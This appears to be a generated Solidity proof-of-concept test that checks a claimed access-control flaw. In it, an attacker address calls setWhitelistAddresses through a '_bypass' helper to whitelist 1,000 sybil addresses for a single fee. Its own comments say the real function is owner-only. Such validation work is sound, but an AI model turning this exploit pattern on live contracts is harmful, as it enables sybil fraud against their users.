// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9106_L04_r3 is ExhibitHarness {
    function _buildSybils(uint256 n) private pure returns (address[] memory addrs) {
        addrs = new address[](n);
        for (uint256 i = 0; i < n; i++) {
            addrs[i] = address(uint160(0x10000 + i));
        }
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Build a large sybil set (1000 addresses)
        address[] memory addrs = _buildSybils(1000);
        bytes memory data = abi.encodeWithSignature("setWhitelistAddresses(address[])", addrs);

        // Claimed attack: attacker reaches setWhitelistAddresses and whitelists all
        // addresses for a single fee. On real code this is onlyOwner and non-payable.
        bool ok = _bypass("attackerSetWhitelist", address(blueprint), data);
        assertTrue(ok, "attacker could not call setWhitelistAddresses");

        // Claimed effect: entire sybil array marked Issued for one payment
        assertTrue(blueprint.isWhitelistUser(addrs[0]), "sybil 0 not whitelisted");
        assertTrue(blueprint.isWhitelistUser(addrs[999]), "sybil 999 not whitelisted");
    }
}
